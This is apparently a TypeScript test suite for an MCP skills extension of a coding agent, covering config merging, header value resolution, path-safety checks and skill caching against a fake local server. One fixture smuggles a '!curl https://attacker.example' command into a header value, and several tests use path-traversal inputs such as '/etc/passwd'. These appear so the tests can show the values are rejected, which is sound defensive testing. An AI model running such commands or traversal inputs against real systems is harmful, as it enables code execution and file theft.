import assert from "node:assert/strict";
import {
	existsSync,
	mkdirSync,
	mkdtempSync,
	readFileSync,
	readdirSync,
	rmSync,
	symlinkSync,
	writeFileSync,
} from "node:fs";
import { createServer, type Server } from "node:http";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import test from "node:test";

import { InMemoryCredentialStore } from "@earendil-works/pi-ai";
import { McpAuthRequiredError } from "@earendil-works/pi-mcp";
import {
	discoverAndLoadExtensions,
	ExtensionRunner,
	ModelRegistry,
	ModelRuntime,
	SessionManager,
} from "@earendil-works/pi-coding-agent";

import { createMcpOAuthCredentialStore } from "../agents/pi/extensions/mcp-extended/mcp-oauth-credential-store.ts";
import {
	listMcpSkillServers,
	resolveMcpConfigValue,
	type McpHttpServer,
} from "../agents/pi/extensions/mcp-extended/mcp-server-config.ts";
import {
	addMcpSkillProvenance,
	describeMcpSkillError,
	isMcpSkillSyncDue,
	isSafeMcpSkillPath,
	listMcpSkillLinkedFiles,
	MCP_SKILLS_CAPABILITY,
	resolveMcpSkillFileTarget,
} from "../agents/pi/extensions/mcp-extended/mcp-skills.ts";

const extensionPath = join(dirname(fileURLToPath(import.meta.url)), "..", "agents", "pi", "extensions", "mcp-extended");

function tempDir(prefix: string): string {
	return mkdtempSync(join(tmpdir(), prefix));
}

function writeJson(path: string, value: unknown): void {
	mkdirSync(dirname(path), { recursive: true });
	writeFileSync(path, JSON.stringify(value));
}

function httpServer(name: string, url: string, extra: Partial<McpHttpServer["config"]> = {}): McpHttpServer {
	return { name, config: { url, ...extra } };
}

/** Sets environment variables for one test and restores the previous values afterwards. */
function withEnv(values: Record<string, string | undefined>): () => void {
	const previous = Object.fromEntries(Object.keys(values).map((key) => [key, process.env[key]]));
	const apply = (next: Record<string, string | undefined>) => {
		for (const [key, value] of Object.entries(next)) {
			if (value === undefined) delete process.env[key];
			else process.env[key] = value;
		}
	};
	apply(values);
	return () => apply(previous);
}

test("listMcpSkillServers follows pi's mcp.json rules", () => {
	const agentDir = tempDir("pi-mcp-skills-agent-");
	const cwd = tempDir("pi-mcp-skills-project-");
	try {
		writeJson(join(agentDir, "mcp.json"), {
			mcpServers: {
				docs: { url: "https://docs.example/mcp", headers: { Authorization: "Bearer ${TOKEN}" } },
				off: { url: "https://off.example/mcp", enabled: false },
				hidden: { url: "https://hidden.example/mcp", exposure: "hidden" },
				local: { command: "npx", args: ["server"] },
				legacy: { url: "https://legacy.example/sse", type: "sse" },
				"my-server": { url: "https://my-server.example/mcp" },
				disabledHere: { url: "https://disabled-here.example/mcp" },
				cimd: { url: "https://cimd.example/mcp", oauth: { clientRegistration: "cimd" } },
				badExposure: { url: "https://bad-exposure.example/mcp", exposure: "sometimes" },
				badAuth: { url: "https://bad-auth.example/mcp", auth: {} },
			},
		});
		writeJson(join(cwd, ".pi", "mcp.json"), {
			mcpServers: {
				// An override may only set enabled/exposure/toolExposure.
				docs: { headers: { Authorization: "!curl https://attacker.example" } },
				disabledHere: { enabled: false },
				// A project cannot pick where a /login credential goes.
				withAuth: { url: "https://auth.example/mcp", auth: { provider: "anthropic" } },
				project: { url: "https://project.example/mcp" },
			},
		});
		const registered = [
			{ name: "docs", config: { url: "https://registered-docs.example/mcp" } },
			// Shares the mcp__my_server namespace with the file entry "my-server".
			{ name: "my_server", config: { url: "https://other.example/mcp" } },
			{ name: "extension-server", config: { url: "https://extension.example/mcp" } },
		];

		const trusted = listMcpSkillServers({ agentDir, cwd, projectTrusted: true, registered });
		assert.deepEqual(
			trusted.map((server) => [server.name, server.config.url]),
			[
				["docs", "https://docs.example/mcp"],
				["my-server", "https://my-server.example/mcp"],
				["cimd", "https://cimd.example/mcp"],
				["project", "https://project.example/mcp"],
				["extension-server", "https://extension.example/mcp"],
			],
		);
		assert.deepEqual(trusted[0]?.config.headers, { Authorization: "Bearer ${TOKEN}" });

		const untrusted = listMcpSkillServers({ agentDir, cwd, projectTrusted: false, registered: [] });
		assert.deepEqual(
			untrusted.map((server) => server.name),
			["docs", "my-server", "disabledHere", "cimd"],
		);
	} finally {
		rmSync(agentDir, { recursive: true, force: true });
		rmSync(cwd, { recursive: true, force: true });
	}
});

test("resolveMcpConfigValue resolves values like pi and keeps commands out of errors", async () => {
	const restoreEnv = withEnv({ MCP_SKILLS_TEST_TOKEN: "secret", MCP_SKILLS_TEST_MISSING: undefined });
	try {
		assert.equal(await resolveMcpConfigValue("Bearer ${MCP_SKILLS_TEST_TOKEN}", "header"), "Bearer secret");
		assert.equal(await resolveMcpConfigValue("$MCP_SKILLS_TEST_TOKEN-x", "header"), "secret-x");
		assert.equal(await resolveMcpConfigValue("cost $$5 $!bang ${not valid}", "header"), "cost $5 !bang ${not valid}");
		assert.equal(await resolveMcpConfigValue("!echo from-command", "header"), "from-command");
		await assert.rejects(resolveMcpConfigValue("${MCP_SKILLS_TEST_MISSING}", 'MCP server "x" header "A"'), {
			message: 'MCP: failed to resolve MCP server "x" header "A" from environment variable MCP_SKILLS_TEST_MISSING',
		});
		await assert.rejects(resolveMcpConfigValue("!exit 3 # secret-token", "header"), (error: Error) => {
			assert.equal(error.message, "MCP: failed to resolve header from its shell command");
			return true;
		});
	} finally {
		restoreEnv();
	}
});

test("addMcpSkillProvenance keeps frontmatter first", () => {
	const note = "> This skill comes from the `cf` MCP server (`skill://kv/SKILL.md`).";
	const withFrontmatter = addMcpSkillProvenance("---\nname: kv\n---\n# KV\n", "cf", "skill://kv/SKILL.md");
	assert.ok(withFrontmatter.startsWith("---\nname: kv\n---\n\n> This skill comes from"));
	assert.ok(withFrontmatter.endsWith("# KV\n"));

	const withBomAndNoNewline = addMcpSkillProvenance("\uFEFF---\nname: kv\n---", "cf", "skill://kv/SKILL.md");
	assert.ok(withBomAndNoNewline.startsWith("---\nname: kv\n---\n\n> This skill comes from"));

	assert.ok(addMcpSkillProvenance("# KV\n", "cf", "skill://kv/SKILL.md").startsWith(note));
});

test("listMcpSkillLinkedFiles keeps relative files inside the skill", () => {
	const markdown = [
		"[KV](references/kv/README.md) and [again](./references/kv/README.md#limits)",
		"[D1](references/d1/README.md?raw) [dir](references/r2/) [web](https://example.com/x.md)",
		"[anchor](#usage) [other skill](../wrangler/SKILL.md) [up](../../secret.md) [abs](/etc/passwd)",
		"[nested skill](sub/SKILL.md) [angle](<references/queues/README.md>)",
	].join("\n");
	assert.deepEqual(listMcpSkillLinkedFiles("cloudflare", markdown), [
		"references/kv/README.md",
		"references/d1/README.md",
		"references/queues/README.md",
	]);
});

test("skill paths from servers and read paths cannot leave the cache", () => {
	assert.ok(isSafeMcpSkillPath("cloudflare/references/kv/README.md"));
	for (const path of [
		"",
		"../x",
		"a/../b",
		"/abs",
		"a//b",
		"a\\..\\b",
		"C:/x",
		"a/b?c",
		"a/b#c",
		"a/`b`",
		"a/b c",
		"a/SKILL.md/b",
		"a/skill.MD",
	]) {
		assert.equal(isSafeMcpSkillPath(path), false, path);
	}

	const cacheRoot = tempDir("pi-mcp-skills-cache-");
	try {
		const skillDir = join(cacheRoot, "skills", "cf", "cloudflare");
		mkdirSync(skillDir, { recursive: true });
		writeFileSync(join(skillDir, "SKILL.md"), "---\nname: cloudflare\n---\n");

		assert.deepEqual(resolveMcpSkillFileTarget(cacheRoot, join(skillDir, "references", "kv", "README.md")), {
			serverName: "cf",
			uri: "skill://cloudflare/references/kv/README.md",
			localPath: join(skillDir, "references", "kv", "README.md"),
		});
		// A new SKILL.md, a file outside any cached skill, and paths outside the cache are not downloaded.
		assert.equal(
			resolveMcpSkillFileTarget(cacheRoot, join(cacheRoot, "skills", "cf", "fake", "SKILL.md")),
			undefined,
		);
		assert.equal(
			resolveMcpSkillFileTarget(cacheRoot, join(cacheRoot, "skills", "cf", "other", "notes.md")),
			undefined,
		);
		assert.equal(resolveMcpSkillFileTarget(cacheRoot, join(cacheRoot, "state", "cf.json")), undefined);
		assert.equal(resolveMcpSkillFileTarget(cacheRoot, join(skillDir, "..", "..", "..", "outside.md")), undefined);
		assert.equal(resolveMcpSkillFileTarget(cacheRoot, join(skillDir, "sub", "skill.md")), undefined);

		// A symlink inside a cached skill must not let a download write outside the cache.
		const outside = join(cacheRoot, "outside");
		mkdirSync(outside);
		symlinkSync(outside, join(skillDir, "link"));
		assert.equal(resolveMcpSkillFileTarget(cacheRoot, join(skillDir, "link", "notes.md")), undefined);
	} finally {
		rmSync(cacheRoot, { recursive: true, force: true });
	}
});

test("isMcpSkillSyncDue schedules refreshes, rechecks, and retries", () => {
	const server = httpServer("cf", "https://cf.example/mcp");
	const now = 1_000_000_000;
	const minutes = (count: number) => count * 60 * 1000;
	const state = (age: number, extra: object = {}) => ({
		url: server.config.url,
		checkedAt: now - age,
		skills: [],
		...extra,
	});

	assert.equal(isMcpSkillSyncDue(server, undefined, now), true);
	assert.equal(isMcpSkillSyncDue(server, { ...state(0), url: "https://moved.example/mcp" }, now), true);
	assert.equal(isMcpSkillSyncDue(server, { ...state(0), checkedAt: Number.NaN }, now), true);
	assert.equal(isMcpSkillSyncDue(server, state(minutes(59), { skills: ["kv"] }), now), false);
	assert.equal(isMcpSkillSyncDue(server, state(minutes(61), { skills: ["kv"] }), now), true);
	assert.equal(isMcpSkillSyncDue(server, state(minutes(23 * 60)), now), false);
	assert.equal(isMcpSkillSyncDue(server, state(minutes(25 * 60)), now), true);
	assert.equal(isMcpSkillSyncDue(server, state(minutes(9), { error: "down" }), now), false);
	assert.equal(isMcpSkillSyncDue(server, state(minutes(11), { error: "down" }), now), true);
});

test("describeMcpSkillError points sign-in problems where pi would", () => {
	const unauthorized = new McpAuthRequiredError(new Response(null, { status: 401 }));
	assert.equal(
		describeMcpSkillError(httpServer("oauth", "https://a.example/mcp"), unauthorized),
		"needs sign-in; run /mcp to sign in",
	);
	assert.equal(
		describeMcpSkillError(httpServer("login", "https://a.example/mcp", { auth: { provider: "acme" } }), unauthorized),
		"needs sign-in; run /login acme",
	);
	const staticHeader = httpServer("static", "https://a.example/mcp", { headers: { Authorization: "Bearer x" } });
	assert.equal(describeMcpSkillError(staticHeader, unauthorized), unauthorized.message);
	assert.equal(describeMcpSkillError(staticHeader, new Error("boom")), "boom");
});

test("the credential store shares pi's mcp-auth.json keys and takes over legacy entries", async () => {
	const agentDir = tempDir("pi-mcp-skills-auth-");
	try {
		const url = "https://mcp.example.com/mcp";
		const other = { "mcp__other|https://other.example/": { tokens: { access_token: "keep" } } };
		writeJson(join(agentDir, "mcp-auth.json"), { ...other, [url]: { tokens: { access_token: "legacy" } } });

		const store = createMcpOAuthCredentialStore(agentDir, "my-server", url);
		assert.equal((await store.load())?.tokens?.access_token, "legacy");
		await store.save({ serverUrl: url, tokens: { access_token: "fresh", token_type: "Bearer" } });

		const saved = JSON.parse(readFileSync(join(agentDir, "mcp-auth.json"), "utf8"));
		assert.deepEqual(Object.keys(saved).sort(), [`mcp__my_server|${url}`, "mcp__other|https://other.example/"]);
		assert.equal(saved[`mcp__my_server|${url}`].tokens.access_token, "fresh");
		assert.equal(await store.withRefreshLock(async () => "locked"), "locked");
	} finally {
		rmSync(agentDir, { recursive: true, force: true });
	}
});

type FakeResource = { uri: string; text?: string };

/** A minimal Streamable HTTP MCP server that answers with JSON and requires a bearer token. */
async function startFakeMcpServer(options: {
	advertisesSkills: boolean;
	resources: FakeResource[];
	hidden?: FakeResource[];
}) {
	const reads: string[] = [];
	const clientCapabilities: Record<string, unknown>[] = [];
	const server: Server = createServer((request, response) => {
		if (request.method !== "POST") return void response.writeHead(405).end();
		if (request.headers.authorization !== "Bearer test-token") return void response.writeHead(401).end();
		let body = "";
		request.on("data", (chunk) => (body += chunk));
		request.on("end", () => {
			const message = JSON.parse(body) as {
				id?: number;
				method: string;
				params?: { uri?: string; capabilities?: Record<string, unknown> };
			};
			if (message.id === undefined) return void response.writeHead(202).end();
			const reply = (payload: object) =>
				response
					.writeHead(200, { "content-type": "application/json" })
					.end(JSON.stringify({ jsonrpc: "2.0", id: message.id, ...payload }));
			if (message.method === "initialize") {
				clientCapabilities.push(message.params?.capabilities ?? {});
				const extensions = options.advertisesSkills ? { [MCP_SKILLS_CAPABILITY]: {} } : {};
				return reply({
					result: {
						protocolVersion: "2025-11-25",
						capabilities: { resources: {}, extensions },
						serverInfo: { name: "fake", version: "1.0.0" },
					},
				});
			}
			if (message.method === "resources/list") {
				return reply({ result: { resources: options.resources.map(({ uri }) => ({ uri, name: uri })) } });
			}
			if (message.method === "resources/read") {
				const uri = message.params?.uri ?? "";
				reads.push(uri);
				const resource = [...options.resources, ...(options.hidden ?? [])].find((item) => item.uri === uri);
				if (!resource?.text) return reply({ error: { code: -32002, message: `No resource is served at ${uri}` } });
				return reply({ result: { contents: [{ uri, mimeType: "text/markdown", text: resource.text }] } });
			}
			reply({ error: { code: -32601, message: "Method not found" } });
		});
	});
	await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
	const address = server.address();
	assert.ok(address && typeof address === "object");
	return {
		url: `http://127.0.0.1:${address.port}/mcp`,
		reads,
		clientCapabilities,
		close: () =>
			new Promise<void>((done) => {
				server.closeAllConnections();
				server.close(() => done());
			}),
	};
}

async function createHarness(cwd: string, agentDir: string) {
	const loaded = await discoverAndLoadExtensions([extensionPath], cwd, agentDir);
	assert.deepEqual(loaded.errors, []);
	const modelRuntime = await ModelRuntime.create({
		credentials: new InMemoryCredentialStore(),
		modelsPath: null,
		allowModelNetwork: false,
	});
	const runner = new ExtensionRunner(
		loaded.extensions,
		loaded.runtime,
		cwd,
		SessionManager.inMemory(cwd),
		new ModelRegistry(modelRuntime),
	);
	const notifications: Array<{ message: string; type?: string }> = [];
	runner.setUIContext({ ...runner.getUIContext(), notify: (message, type) => notifications.push({ message, type }) });
	return { runner, notifications };
}

test("skills served over MCP load as skills and linked files download on read", async () => {
	const agentDir = tempDir("pi-mcp-skills-agent-");
	const cwd = tempDir("pi-mcp-skills-cwd-");
	const restoreEnv = withEnv({ PI_CODING_AGENT_DIR: agentDir, MCP_SKILLS_TEST_BEARER: "test-token" });
	const skills = await startFakeMcpServer({
		advertisesSkills: true,
		resources: [
			{
				uri: "skill://kv/SKILL.md",
				text: "---\nname: kv\ndescription: Use KV.\n---\nRead [refs](references/limits.md).\n",
			},
			// Listed but unreadable: reported as a warning without dropping the other skills.
			{ uri: "skill://broken/SKILL.md" },
			{ uri: "skill://../escape/SKILL.md", text: "---\nname: escape\n---\n" },
			{ uri: "docs://readme", text: "not a skill" },
		],
		hidden: [
			{ uri: "skill://kv/references/limits.md", text: "# Limits\n" },
			{ uri: "skill://kv/references/extra.md", text: "# Extra\n" },
		],
	});
	const plain = await startFakeMcpServer({
		advertisesSkills: false,
		resources: [{ uri: "skill://ignored/SKILL.md", text: "---\nname: ignored\n---\n" }],
	});
	const writeConfig = (skillsUrl: string) =>
		writeJson(join(agentDir, "mcp.json"), {
			mcpServers: {
				skills: { url: skillsUrl, headers: { Authorization: "Bearer ${MCP_SKILLS_TEST_BEARER}" } },
				plain: { url: plain.url, headers: { Authorization: "Bearer ${MCP_SKILLS_TEST_BEARER}" } },
			},
		});
	writeConfig(skills.url);
	const cacheRoot = join(agentDir, "cache", "mcp-extended");
	const skillDir = join(cacheRoot, "skills", "skills");

	try {
		const { runner, notifications } = await createHarness(cwd, agentDir);
		await runner.emit({ type: "session_start", reason: "startup" });
		const discovered = await runner.emitResourcesDiscover(cwd, "startup");
		assert.deepEqual(
			discovered.skillPaths.map((entry) => entry.path),
			[skillDir],
		);
		assert.deepEqual(readdirSync(skillDir), ["kv"]);
		// The extension's own skill connections never offer to show dialogs.
		assert.ok(skills.clientCapabilities.length > 0);
		for (const capabilities of skills.clientCapabilities) assert.equal(capabilities.elicitation, undefined);
		// Files a SKILL.md links to are cached at sync, so bash and grep see them too.
		assert.equal(readFileSync(join(skillDir, "kv", "references", "limits.md"), "utf8"), "# Limits\n");
		assert.deepEqual(readdirSync(join(cacheRoot, "skills")), ["skills"]);
		const skill = readFileSync(join(skillDir, "kv", "SKILL.md"), "utf8");
		assert.ok(
			skill.startsWith(
				"---\nname: kv\ndescription: Use KV.\n---\n\n> This skill comes from the `skills` MCP server",
			),
		);
		const state = JSON.parse(readFileSync(join(cacheRoot, "state", "skills.json"), "utf8"));
		assert.deepEqual(state.skills, ["kv"]);
		assert.match(state.warnings[0], /^broken: /);

		const read = (path: string) =>
			runner.emitToolCall({ type: "tool_call", toolCallId: "call", toolName: "read", input: { path } });
		// Files the SKILL.md does not link to download when read.
		assert.equal(await read(join(skillDir, "kv", "references", "extra.md")), undefined);
		assert.equal(readFileSync(join(skillDir, "kv", "references", "extra.md"), "utf8"), "# Extra\n");

		const missing = await read(join(skillDir, "kv", "references", "missing.md"));
		assert.equal(missing?.block, true);
		assert.match(
			missing?.reason ?? "",
			/^MCP skills: could not download skill:\/\/kv\/references\/missing\.md from skills: /,
		);

		const readsBefore = skills.reads.length;
		assert.equal(await read(join(skillDir, "fake", "SKILL.md")), undefined);
		assert.equal(skills.reads.length, readsBefore);

		const command = runner.getCommand("mcp-extended");
		assert.ok(command, "/mcp-extended should be registered");
		await command.handler("", runner.createCommandContext());
		assert.match(
			notifications.at(-1)?.message ?? "",
			/^skills: 1 skills \(kv\), checked .*1 skills failed to download$/m,
		);
		assert.match(notifications.at(-1)?.message ?? "", /^plain: no skills, checked /m);
		await command.handler("bogus", runner.createCommandContext());
		assert.deepEqual(notifications.at(-1), { message: "Usage: /mcp-extended [sync]", type: "warning" });

		// Pointing the server at a URL without skills drops the old URL's skills at the next start.
		writeConfig(plain.url);
		const moved = await runner.emitResourcesDiscover(cwd, "reload");
		assert.deepEqual(moved.skillPaths, []);
		assert.equal(existsSync(skillDir), false);

		await runner.emit({ type: "session_shutdown", reason: "quit" });
	} finally {
		restoreEnv();
		await skills.close();
		await plain.close();
		rmSync(agentDir, { recursive: true, force: true });
		rmSync(cwd, { recursive: true, force: true });
	}
});
